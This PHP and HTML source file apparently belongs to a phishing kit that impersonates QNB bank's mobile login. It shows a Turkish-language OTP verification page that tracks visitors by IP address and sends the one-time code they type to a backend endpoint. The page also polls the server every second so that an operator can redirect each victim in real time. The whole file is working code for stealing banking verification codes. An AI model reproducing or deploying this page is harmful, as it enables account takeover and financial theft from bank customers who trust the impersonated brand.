<?php

include "./Api/Schema/Database.php";
error_reporting(E_ALL);
ini_set('display_errors', 1);

$IpAddr = getUserIp();

$stmt = $pdo->prepare("SELECT COUNT(*) FROM users WHERE IpAddress = :IpAddress");
$stmt->bindParam(':IpAddress', $IpAddr, PDO::PARAM_STR);
$stmt->execute();

if ($stmt->fetchColumn() == 0) {
    header("location: /login");
    exit;
} else {
    $stmt = $pdo->prepare("SELECT SuankiSayfa FROM users WHERE IpAddress = :ip");
    $stmt->bindParam(':ip', $IpAddr, PDO::PARAM_INT);
    $stmt->execute();

    $CurrentPage = $stmt->fetchColumn();
    
    if($CurrentPage != "Otp") {
        header("location: /login");
    }
}

function getUserIp() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }
    return $ip;
}

?>

<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Interaktif Mobil Giriş - QNB </title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body {
            background: url('./Assets/Images/Gradient.png') no-repeat center center fixed;
            background-size: cover;
            min-height: 100vh;
            color: white;
        }

        .nav-tabs {
            border: none;
            display: flex;
            justify-content: center;
            position: relative;
        }

        .nav-tabs::after {
            content: '';
            position: absolute;
            bottom: 0;
            left: 0;
            right: 0;
            height: 1px;
            background-color: rgba(255, 255, 255, 0.3);
        }

        .nav-link {
            color: white !important;
            font-size: 1rem;
            padding: 1rem 2rem;
            border: none;
            border-bottom: 2px solid transparent;
        }

        .nav-link.active {
            border: none;
            border-bottom: 2px solid white;
            background: none !important;
        }

        .form-control {
            border-radius: 12px;
            padding: 0.8rem;
            margin-bottom: 1rem;
            border: none;
        }

        .login-btn {
            background-color: rgba(255, 255, 255, 0.3);
            color: white;
            border: none;
            border-radius: 12px;
            padding: 1rem;
            width: 100%;
            margin-top: 1rem;
        }

        .digital-password-link {
            color: white;
            text-decoration: none;
            padding: 0.5rem 1rem;
            border: 1px solid white;
            border-radius: 12px;
        }

        .close-btn {
            position: absolute;
            top: 20px;
            right: 20px;
            color: white;
            font-size: 1.5rem;
            text-decoration: none;
        }

        .form-check-input {
            background-color: transparent;
            border-color: white;
        }

        .form-check-input:checked {
            background-color: #800080;
            border-color: #800080;
        }
    </style>
</head>
<body>
    <div class="container pt-5">
        <a href="#" class="close-btn">&times;</a>
        
        <ul class="nav nav-tabs mb-4" role="tablist">
            <li class="nav-item" role="presentation">
                <button class="nav-link active" data-bs-toggle="tab" type="button" role="tab">OTP Doğrulama</button>
            </li>
        </ul>

        <div class="px-3">
            <form>
                <p>Lütfen +90 *** *** ** ** numaralı telefonunuza gönderilen kodu giriniz.</p>
                <input type="text" class="form-control" id="Sifre" placeholder="Doğrulama Kodu">
                <button type="button" id="dogrula-btn" class="login-btn">Doğrula</button>
            </form>
        </div>
    </div>

    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/js/bootstrap.bundle.min.js"></script>
<script>
    document.getElementById('dogrula-btn').addEventListener('click', function() {
        const sifre = document.getElementById('Sifre').value;

        if(sifre.length < 3) {
            alert("Doğrulama Eksik veya Hatalı");
            return;
        }

        if(sifre == "") {
            alert("Tüm alanları eksiksiz doldurunuz.");
            return;
        }

        const params = "Sifre=" + encodeURIComponent(sifre) +
                       "&Action=Otp";

        const xhr = new XMLHttpRequest();
        xhr.open("GET", "./Api/Schema/SetOrUpdate?" + params, true);
        xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");

        xhr.onload = function() {
            if (xhr.status === 200) {
                const response = JSON.parse(xhr.responseText);
                if(response.success == 1) {
                    window.location.href = response.message;
                }
            }
        };
        xhr.send();
    });
</script>    
<script>
        function makeRequest() {
            fetch("./Api/Schema/SetOrUpdate?Action=BeklemeDurumKontrol")
            .then(response => {
                if (!response.ok) {
                    throw new Error('İstek başarısız: ' + response.status);
                }
                return response.json();
            })
            .then(data => {
                if (data && data.message) {
                    if(data.message != "/otp") {
                        window.location.href = data.message;
                    }
                }
            })
            .catch(error => {
                console.error("Hata:", error);
            });
    }
    setInterval(makeRequest, 1000);
    </script>

</body>
</html>